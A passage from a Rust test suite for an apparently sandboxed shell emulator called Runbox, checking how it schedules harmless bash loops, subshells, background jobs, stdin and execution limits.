            "for ((i=3; i<5; i++)); do echo wrong; done; echo \"$i\"",
            0,
            "3\n",
            0,
        ),
        ("for ((i=0; i<1; i++)); do true; done; echo wrong", 1, "", 1),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_loop_iterations: limit,
                ..AnalysisLimits::default()
            });
            let intent = scheduled_bash(script);
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                loop {
                    if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                        break result;
                    }
                }
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(
                result.stdout,
                expected.as_bytes(),
                "{script}, scheduled={scheduled}"
            );
            assert_eq!(result.exit_code, status, "{script}, scheduled={scheduled}");
        }
    }
}

#[test]
fn cooperative_arithmetic_for_waits_for_background_jobs() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "for ((i=0; i<2; i++)); do true & wait \"$!\"; echo \"$i:$?\"; done",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    for _ in 0..64 {
        let Some(slice) = runbox.run_next_process_slice().unwrap() else {
            break;
        };
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"0:0\n1:0\n");
    assert_eq!(
        runbox
            .host()
            .processes()
            .iter()
            .filter(|process| process.parent == Some(parent))
            .count(),
        2
    );
}

#[test]
fn cooperative_bash_while_conditions_yield_between_pipelines() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "while printf A >> /tmp/while-order; printf B >> /tmp/while-order; false; \
             do echo wrong; done; echo done",
        ))
        .unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/while-order", Engine::Runbox, 0),
        Some(b"A".to_vec())
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"done\n");
    assert_eq!(
        runbox.host().virtual_file("/tmp/while-order"),
        Some(&b"AB"[..])
    );
}

#[test]
fn cooperative_bash_while_and_until_preserve_flow_and_results() {
    for (script, expected, status) in [
        (
            "x=0; while [ \"$x\" -lt 2 ]; do echo \"$x\"; x=$((x + 1)); done",
            "0\n1\n",
            0,
        ),
        (
            "x=0; until [ \"$x\" -ge 2 ]; do x=$((x + 1)); echo \"$x\"; done",
            "1\n2\n",
            0,
        ),
        (
            "x=0; while echo \"c$x\"; [ \"$x\" -lt 2 ]; do echo \"b$x\"; x=$((x + 1)); done",
            "c0\nb0\nc1\nb1\nc2\n",
            0,
        ),
        (
            "x=0; while [ \"$x\" -lt 2 ]; do x=$((x + 1)); continue; echo wrong; done; echo \"$x\"",
            "2\n",
            0,
        ),
        (
            "while true; do echo first; break; done; echo after",
            "first\nafter\n",
            0,
        ),
        ("while true; do exit 7; done; echo wrong", "", 7),
        ("while exit 7; do echo wrong; done; echo wrong", "", 7),
        ("while false; do echo wrong; done; echo $?", "0\n", 0),
        ("! until true; do echo wrong; done; echo $?", "1\n", 0),
        (
            "for x in a b; do while true; do echo \"$x\"; break; done; done",
            "a\nb\n",
            0,
        ),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits::default());
            let intent = scheduled_bash(script);
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                loop {
                    if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                        break result;
                    }
                }
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(
                result.stdout,
                expected.as_bytes(),
                "{script}, scheduled={scheduled}"
            );
            assert_eq!(result.exit_code, status, "{script}, scheduled={scheduled}");
        }
    }
}

#[test]
fn cooperative_while_condition_waits_for_background_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "while true & wait \"$!\"; do echo once; break; done",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    for _ in 0..32 {
        let Some(slice) = runbox.run_next_process_slice().unwrap() else {
            break;
        };
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"once\n");
    assert!(runbox
        .host()
        .processes()
        .iter()
        .any(|process| process.parent == Some(parent)));
}

#[test]
fn cooperative_while_preserves_loop_limits() {
    for (limit, script, expected, status) in [
        (
            0,
            "while true; do echo wrong; done; echo after",
            "after\n",
            0,
        ),
        (
            1,
            "while false; do echo wrong; done; echo after",
            "after\n",
            0,
        ),
        (1, "while true; do break; done; echo after", "after\n", 0),
        (1, "while true; do true; done; echo wrong", "", 1),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_loop_iterations: limit,
                ..AnalysisLimits::default()
            });
            let intent = scheduled_bash(script);
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                loop {
                    if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                        break result;
                    }
                }
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(
                result.stdout,
                expected.as_bytes(),
                "{script}, scheduled={scheduled}"
            );
            assert_eq!(result.exit_code, status, "{script}, scheduled={scheduled}");
        }
    }
}

#[test]
fn cooperative_bash_for_loop_yields_between_iterations() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "for value in A C; do printf \"$value\" >> /tmp/for-order; done; echo done",
        ))
        .unwrap();
    runbox
        .process_intent(scheduled_bash(
            "printf B >> /tmp/for-order; printf D >> /tmp/for-order",
        ))
        .unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/for-order", Engine::Runbox, 0),
        Some(b"A".to_vec())
    );
    let second = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(second.result.is_none());
    assert_ne!(first.id, second.id);
    assert_eq!(
        runbox.run_next_process_slice().unwrap().unwrap().id,
        first.id
    );
    assert_eq!(
        runbox.run_next_process_slice().unwrap().unwrap().id,
        second.id
    );
    assert_eq!(
        runbox.host().virtual_file("/tmp/for-order"),
        Some(&b"ABCD"[..])
    );
    let completed = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(completed.id, first.id);
    assert_eq!(completed.result.unwrap().stdout, b"done\n");
}

#[test]
fn cooperative_bash_for_loops_preserve_flow_and_results() {
    for (script, expected, status) in [
        (
            "for x in a b; do echo \"$x\"; done; echo \"$x\"",
            "a\nb\nb\n",
            0,
        ),
        (
            "for x in a b; do echo \"$x\"; continue; echo wrong; done",
            "a\nb\n",
            0,
        ),
        (
            "for x in a b; do for y in 1 2; do echo \"$x$y\"; done; done",
            "a1\na2\nb1\nb2\n",
            0,
        ),
        ("set --; for x; do echo wrong; done; echo $?", "0\n", 0),
        ("set --; ! for x; do echo wrong; done; echo $?", "1\n", 0),
        (
            "for x in a b; do echo \"$x\"; break; done; echo after",
            "a\nafter\n",
            0,
        ),
        ("for x in a b; do exit 7; done; echo wrong", "", 7),
        ("! for x in a b; do false; done; echo $?", "0\n", 0),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits::default());
            let intent = scheduled_bash(script);
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                loop {
                    if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                        break result;
                    }
                }
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(
                result.stdout,
                expected.as_bytes(),
                "{script}, scheduled={scheduled}"
            );
            assert_eq!(result.exit_code, status, "{script}, scheduled={scheduled}");
        }
    }
}

#[test]
fn cooperative_bash_for_loop_preserves_iteration_limits() {
    for (limit, success) in [(1, false), (2, true)] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_loop_iterations: limit,
            ..AnalysisLimits::default()
        });
        runbox
            .process_intent(scheduled_bash(
                "for x in a b; do printf \"$x\" >> /tmp/loop-limit; done",
            ))
            .unwrap();
        let result = loop {
            match runbox.run_next_process_slice().unwrap() {
                Some(slice) if slice.result.is_some() => break slice.result.unwrap(),
                Some(_) => {}
                None => panic!("loop did not complete"),
            }
        };
        assert_eq!(result.exit_code == 0, success, "limit={limit}");
        assert_eq!(
            runbox.host().virtual_file("/tmp/loop-limit"),
            Some(if success { b"ab".as_slice() } else { b"a" })
        );
    }
}

#[test]
fn cooperative_for_loops_wait_for_background_jobs() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "for x in a b; do true & wait \"$!\"; echo \"$x:$?\"; done",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    for _ in 0..64 {
        let Some(slice) = runbox.run_next_process_slice().unwrap() else {
            break;
        };
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"a:0\nb:0\n");
    assert_eq!(
        runbox
            .host()
            .processes()
            .iter()
            .filter(|process| process.parent == Some(parent))
            .count(),
        2
    );
}

#[test]
fn cooperative_for_loop_retains_jobs_between_iterations() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "for x in a b; do printf \"$x\" >> /tmp/for-jobs & done; wait; cat /tmp/for-jobs",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    for _ in 0..64 {
        let Some(slice) = runbox.run_next_process_slice().unwrap() else {
            break;
        };
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let mut output = result.unwrap().stdout;
    output.sort_unstable();
    assert_eq!(output, b"ab");
    assert_eq!(
        runbox
            .host()
            .processes()
            .iter()
            .filter(|process| process.parent == Some(parent))
            .count(),
        2
    );
}

#[test]
fn cooperative_bash_subshell_groups_yield_without_leaking_state() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "(printf A >> /tmp/subshell; printf B >> /tmp/subshell; value=inner); \
             echo \"<$value>\"",
        ))
        .unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/subshell", Engine::Runbox, 0),
        Some(b"A".to_vec())
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"<>\n");
    assert_eq!(
        runbox.host().virtual_file("/tmp/subshell"),
        Some(&b"AB"[..])
    );
}

#[test]
fn cooperative_subshell_background_jobs_and_exit_remain_isolated() {
    for (script, expected) in [
        ("(true &); echo \"<$!>\"", "<>\n"),
        (
            "(true & wait \"$!\"; echo \"$?\"); echo \"<$!>\"",
            "0\n<>\n",
        ),
        ("(exit 7); echo \"$?\"", "7\n"),
    ] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox.process_intent(scheduled_bash(script)).unwrap();
        let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
        let mut result = None;
        for _ in 0..32 {
            let Some(slice) = runbox.run_next_process_slice().unwrap() else {
                break;
            };
            if slice.id == parent && slice.result.is_some() {
                result = slice.result;
            }
        }
        assert_eq!(result.unwrap().stdout, expected.as_bytes(), "{script}");
    }
}

#[test]
fn cooperative_bash_negated_groups_yield_and_invert_status() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "! { printf A >> /tmp/negated; printf B >> /tmp/negated; false; }; echo $?",
        ))
        .unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/negated", Engine::Runbox, 0),
        Some(b"A".to_vec())
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"0\n");
    assert_eq!(runbox.host().virtual_file("/tmp/negated"), Some(&b"AB"[..]));
}

#[test]
fn cooperative_bash_groups_preserve_shell_state_and_wait_for_children() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "{ value=outer; { value=inner; echo nested; }; \
             printf child > /tmp/group-child & wait; echo $?; false; } \
             || echo recovered; echo \"$value\"; cat /tmp/group-child",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"nested\n0\nrecovered\ninner\nchild");
    assert_eq!(result.exit_code, 0);
    assert!(runbox
        .host()
        .processes()
        .iter()
        .any(|process| process.parent == Some(parent)));
}

#[test]
fn cooperative_bash_groups_preserve_status_and_stdin() {
    for (script, input, expected, consumed) in [
        (
            "{ false && echo wrong; }; echo $?",
            b"".as_slice(),
            b"1\n".as_slice(),
            0,
        ),
        ("false && { echo wrong; }; echo done", b"", b"done\n", 0),
        ("! { true; }; echo $?", b"", b"1\n", 0),
        ("! { false; } && echo inverted", b"", b"inverted\n", 0),
        (
            r#"(read -r value; echo "$value"); read -r value; echo "$value""#,
            b"one\ntwo\n",
            b"one\ntwo\n",
            8,
        ),
        (
            r#"{ read -r value; printf '<%s>' "$value"; }; printf end"#,
            b"one\nrest\n",
            b"<one>end",
            4,
        ),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits::default());
            let mut intent = scheduled_bash(script);
            intent.stdin = input.to_vec();
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                loop {
                    if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                        break result;
                    }
                }
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.stdout, expected, "{script}, scheduled={scheduled}");
            assert_eq!(result.stdin_consumed, Some(consumed), "{script}");
        }
    }
}

#[test]
fn interrupted_bash_group_releases_nested_wait_redirection() {
    for script in [
        "{ true && true && true && true & wait > /tmp/group-wait; }",
        "(true && true && true && true & wait > /tmp/group-wait)",
        "while true && true && true && true & wait > /tmp/group-wait; do break; done",
        "for ((i=0; i<1; i++)); do true && true && true && true & wait > /tmp/group-wait; done",
        "case x in x) true && true && true && true & wait > /tmp/group-wait;; esac",
        "if true && true && true && true & wait > /tmp/group-wait; then true; fi",
    ] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox.process_intent(scheduled_bash(script)).unwrap();
        let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
        runbox.run_next_process_slice().unwrap().unwrap();
        let waiting = runbox.run_next_process_slice().unwrap().unwrap();
        assert_eq!(waiting.id, parent);
        assert!(waiting.result.is_none());
        assert_eq!(runbox.host().open_virtual_file_count(), Some(1));
        assert!(runbox.interrupt_suspended_process(parent).unwrap());
        assert_eq!(runbox.host().open_virtual_file_count(), Some(0));
    }
}

#[test]
fn cooperative_slices_retain_per_process_budgets_and_pending_work() {
    use emulator_core::ProcessState;

    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_execution_steps: Some(4),
        ..AnalysisLimits::default()
    });
    for _ in 0..2 {
        runbox
            .process_intent(scheduled_bash("echo one; echo two; echo three"))
            .unwrap();
    }
    let first = runbox.run_next_process_slice().unwrap().unwrap().id;
    let second = runbox.run_next_process_slice().unwrap().unwrap().id;
    assert_eq!(runbox.run_next_process_slice().unwrap().unwrap().id, first);
    assert_eq!(runbox.run_next_process_slice().unwrap().unwrap().id, second);
    assert!(runbox.run_next_process_slice().is_err());
    assert_eq!(
        runbox.host().processes()[0].state,
        ProcessState::Interrupted
    );
    assert_eq!(runbox.host().processes()[1].state, ProcessState::Suspended);

    runbox.process_intent(scheduled_bash("echo fresh")).unwrap();
    let fresh = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(fresh.result.unwrap().stdout, b"fresh\n");
    assert_eq!(runbox.host().processes()[1].state, ProcessState::Suspended);
    assert!(runbox.run_next_process_slice().is_err());
    assert_eq!(
        runbox.host().processes()[1].state,
        ProcessState::Interrupted
    );
}

#[test]
fn cooperative_scheduler_handles_synchronous_work_and_legacy_draining() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash("echo one; echo two"))
        .unwrap();
    let mut utility = scheduled_bash("");
    utility.program = "missing-program".into();
    utility.args.clear();
    runbox.process_intent(utility).unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert!(matches!(
        runbox.emulate(RunboxInput::BashScript("echo separate".into())),
        Err(RunboxError::SchedulerBusy)
    ));
    let synchronous = runbox.run_next_process_slice().unwrap().unwrap();
    assert_ne!(synchronous.id, first.id);
    assert_eq!(synchronous.result.unwrap().exit_code, 1);
    assert!(runbox.run_next_process().unwrap());
    assert!(!runbox.run_next_process().unwrap());
    assert!(runbox
        .emulate(RunboxInput::BashScript("echo separate".into()))
        .is_ok());
}

#[test]
fn cooperative_scheduler_preserves_queued_work_on_error_and_busy_context() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let mut first = scheduled_bash("echo one");
    first.depth = runbox.host().limits().max_depth + 1;
    runbox.process_intent(first).unwrap();
    runbox.process_intent(scheduled_bash("echo two")).unwrap();

    runbox.host_mut().begin_execution();
    assert!(matches!(
        runbox.run_next_process_slice(),
        Err(RunboxError::SchedulerBusy)
    ));
    runbox.host_mut().end_execution();
    assert!(runbox.run_next_process_slice().is_err());
    assert_eq!(
        runbox.host().processes()[1].state,
        emulator_core::ProcessState::Queued
    );
    let result = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(result.result.unwrap().stdout, b"two\n");
}

#[test]
fn queued_interpreter_input_limits_interrupt_and_preserve_pending_work() {
    for (program, arguments) in [
        ("bash", vec!["-c", "echo too long"]),
        ("cmd.exe", vec!["/c", "echo too long"]),
        ("cscript.exe", vec!["/tmp/long.js"]),
    ] {
        for cooperative in [true, false] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_input_bytes: 3,
                ..AnalysisLimits::default()
            });
            runbox
                .host_mut()
                .write_file(
                    "/tmp/long.js",
                    b"WScript.Echo('too long')",
                    false,
                    Engine::Runbox,
                    0,
                )
                .unwrap();
            let mut first = scheduled_bash("");
            first.program = program.into();
            first.args = arguments
                .iter()
                .map(|argument| (*argument).into())
                .collect();
            runbox.process_intent(first).unwrap();
            runbox.process_intent(scheduled_bash("ok")).unwrap();
            let result = if cooperative {
                runbox.run_next_process_slice().map(|_| ())
            } else {
                runbox.run_next_process().map(|_| ())
            };
            assert!(matches!(
                result,
                Err(RunboxError::Host(
                    emulator_core::HostError::InputLimit { .. }
                ))
            ));
            assert_eq!(
                runbox.host().processes()[0].state,
                emulator_core::ProcessState::Interrupted
            );
            assert_eq!(
                runbox.host().processes()[1].state,
                emulator_core::ProcessState::Queued
            );
        }
    }
}

#[test]
fn cooperative_shell_file_and_stdin_scripts_yield_between_pipelines() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .write_file(
            "/tmp/script.sh",
            b"printf A >> /tmp/order; echo \"$1\"",
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();
    let mut file = scheduled_bash("");
    file.args = vec!["script.sh".into(), "argument".into()];
    let mut stdin = scheduled_bash("");
    stdin.args.clear();
    stdin.stdin = b"printf B >> /tmp/order; echo input".to_vec();
    runbox.process_intent(file).unwrap();
    runbox.process_intent(stdin.clone()).unwrap();

    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    let second = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(second.result.is_none());
    assert_eq!(
        runbox.host_mut().read_file("/tmp/order", Engine::Runbox, 0),
        Some(b"AB".to_vec())
    );
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(first.result.unwrap().stdout, b"argument\n");
    let second = runbox.run_next_process_slice().unwrap().unwrap();
    let result = second.result.unwrap();
    assert_eq!(result.stdout, b"input\n");
    assert_eq!(result.stdin_consumed, Some(stdin.stdin.len()));
}

#[test]
fn suspended_process_can_be_interrupted_without_running_remaining_commands() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "echo started; echo never > /tmp/should-not-exist",
        ))
        .unwrap();
    runbox.process_intent(scheduled_bash("echo next")).unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    runbox.host_mut().begin_execution();
    assert!(matches!(
        runbox.interrupt_suspended_process(first.id),
        Err(RunboxError::SchedulerBusy)
    ));
    runbox.host_mut().end_execution();
    assert!(runbox.interrupt_suspended_process(first.id).unwrap());
    assert!(!runbox.interrupt_suspended_process(first.id).unwrap());
    assert_eq!(
        runbox.host().processes()[0].state,
        emulator_core::ProcessState::Interrupted
    );
    assert!(runbox
        .host()
        .virtual_file("/tmp/should-not-exist")
        .is_none());
    assert_eq!(
        runbox
            .run_next_process_slice()
            .unwrap()
            .unwrap()
            .result
            .unwrap()
            .stdout,
        b"next\n"
    );
}
#[test]
fn bash_external_process_receives_exact_binary_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .write_file(
            "/tmp/input.bin",
            &[0, 0xff, b'\n', b'x'],
            false,
            Engine::Bash,
            0,
        )
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "/usr/bin/base64 < /tmp/input.bin".into()],
            command_line: "bash -c '/usr/bin/base64 < /tmp/input.bin'".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["AP8KeA=="]);
}

#[test]
fn cooperative_bash_background_pipeline_runs_as_isolated_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "value=child; echo \"$value\" > /tmp/child & value=parent; echo \"$value\" > /tmp/parent",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    assert!(runbox
        .run_next_process_slice()
        .unwrap()
        .unwrap()
        .result
        .is_none());
    let records = runbox.host().processes();
    assert_eq!(records.len(), 2);
    assert_eq!(records[1].parent, Some(parent));
    assert_eq!(records[1].command_line, "echo \"$value\" > /tmp/child");
    let child = records[1].id;
    let child_result = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(child_result.id, child);
    assert_eq!(child_result.result.unwrap().exit_code, 0);
    while runbox.run_next_process_slice().unwrap().is_some() {}
    assert_eq!(
        runbox.host_mut().read_file("/tmp/child", Engine::Runbox, 0),
        Some(b"child\n".to_vec())
    );
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/parent", Engine::Runbox, 0),
        Some(b"parent\n".to_vec())
    );
}

#[test]
fn background_child_shares_parent_execution_budget() {
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_execution_steps: Some(4),
        ..AnalysisLimits::default()
    });
    runbox
        .process_intent(scheduled_bash("echo child & echo parent"))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let child = runbox.run_next_process_slice().unwrap().unwrap();
    assert_ne!(child.id, parent);
    assert_eq!(child.result.unwrap().stdout, b"child\n");
    assert!(matches!(
        runbox.run_next_process_slice(),
        Err(RunboxError::Host(
            emulator_core::HostError::ExecutionStepLimit
        ))
    ));
    assert_eq!(
        runbox.host().processes()[0].state,
        emulator_core::ProcessState::Interrupted
    );
}

#[test]
fn background_failure_does_not_change_parent_launch_status() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash("false & echo \"$?\""))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let child = runbox.run_next_process_slice().unwrap().unwrap();
    assert_ne!(child.id, parent);
    assert_eq!(child.result.unwrap().exit_code, 1);
    let parent_result = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(parent_result.id, parent);
    assert_eq!(parent_result.result.unwrap().stdout, b"0\n");
}

#[test]
fn background_pid_expands_to_the_registered_process_id() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash("true & echo \"${!}:$!suffix\""))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let child = runbox.run_next_process_slice().unwrap().unwrap();
    assert_ne!(child.id, parent);
    let expected = format!("{}:{}suffix\n", child.id.0, child.id.0);
    let parent = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(parent.result.unwrap().stdout, expected.as_bytes());
}

#[test]
fn background_pid_is_initially_unset_and_tracks_the_latest_job() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "echo \"${!}\"; true & echo \"$!\"; false & echo \"$!\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let children: Vec<_> = runbox
        .host()
        .processes()
        .iter()
        .filter(|process| process.parent == Some(parent))
        .map(|process| process.id.0)
        .collect();
    assert_eq!(children.len(), 2);
    assert_eq!(
        result.unwrap().stdout,
        format!("\n{}\n{}\n", children[0], children[1]).as_bytes()
    );
}

#[test]
fn background_launch_limit_stops_parent_and_preserves_pending_work() {
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_child_processes: 2,
        ..AnalysisLimits::default()
    });
    runbox
        .process_intent(scheduled_bash("echo child & echo parent"))
        .unwrap();
    runbox
        .process_intent(scheduled_bash("echo pending"))
        .unwrap();
    assert!(matches!(
        runbox.run_next_process_slice(),
        Err(RunboxError::Host(
            emulator_core::HostError::ChildProcessLimit
        ))
    ));
    assert_eq!(
        runbox.host().processes()[0].state,
        emulator_core::ProcessState::Interrupted
    );
    assert_eq!(
        runbox.host().processes()[1].state,
        emulator_core::ProcessState::Queued
    );
}

#[test]
fn background_stdin_is_isolated_and_parent_retains_its_input() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let mut intent = scheduled_bash("read child & read parent; echo \"$parent\"");
    intent.stdin = b"hello\n".to_vec();
    runbox.process_intent(intent).unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let child = runbox.run_next_process_slice().unwrap().unwrap();
    assert_ne!(child.id, parent);
    assert_ne!(child.result.unwrap().exit_code, 0);
    assert!(runbox
        .run_next_process_slice()
        .unwrap()
        .unwrap()
        .result
        .is_none());
    let result = runbox.run_next_process_slice().unwrap().unwrap();
    let result = result.result.unwrap();
    assert_eq!(result.stdout, b"hello\n");
    assert_eq!(result.stdin_consumed, Some(6));
}

#[test]
fn final_background_pipeline_outlives_completed_parent() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash("echo child &"))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(parent.result.unwrap().exit_code, 0);
    let child = runbox.run_next_process_slice().unwrap().unwrap();
    assert_ne!(child.id, parent.id);
    assert_eq!(child.result.unwrap().stdout, b"child\n");
    assert!(runbox.run_next_process_slice().unwrap().is_none());
}

#[test]
fn background_pipeline_external_process_has_background_parent() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash("missing-program &"))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let child = runbox.run_next_process_slice().unwrap().unwrap().id;
    let records = runbox.host().processes();
    assert_eq!(records[1].parent, Some(parent));
    assert_eq!(records[2].program, "missing-program");
    assert_eq!(records[2].parent, Some(child));
}

#[test]
fn conditional_background_list_runs_wholly_in_a_cooperative_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "printf A >> /tmp/order && printf B >> /tmp/order & printf P >> /tmp/order",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    assert_eq!(runbox.host().processes().len(), 2);
    assert!(runbox.host().virtual_file("/tmp/order").is_none());
    let child = runbox.host().processes()[1].id;
    assert_eq!(runbox.host().processes()[1].parent, Some(parent));
    assert_eq!(
        runbox.host().processes()[1].command_line,
        "printf A >> /tmp/order && printf B >> /tmp/order"
    );
    assert_eq!(runbox.run_next_process_slice().unwrap().unwrap().id, child);
    assert_eq!(runbox.run_next_process_slice().unwrap().unwrap().id, parent);
    assert_eq!(runbox.run_next_process_slice().unwrap().unwrap().id, child);
    assert_eq!(
        runbox.host_mut().read_file("/tmp/order", Engine::Runbox, 0),
        Some(b"APB".to_vec())
    );
}

#[test]
fn conditional_background_lists_short_circuit_in_child() {
    for (condition, expected_code) in [("false &&", 1), ("true ||", 0)] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox
            .process_intent(scheduled_bash(&format!(
                "{condition} echo skipped & echo after"
            )))
            .unwrap();
        let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
        let child = runbox.host().processes()[1].id;
        let mut parent_result = None;
        let mut child_result = None;
        while let Some(slice) = runbox.run_next_process_slice().unwrap() {
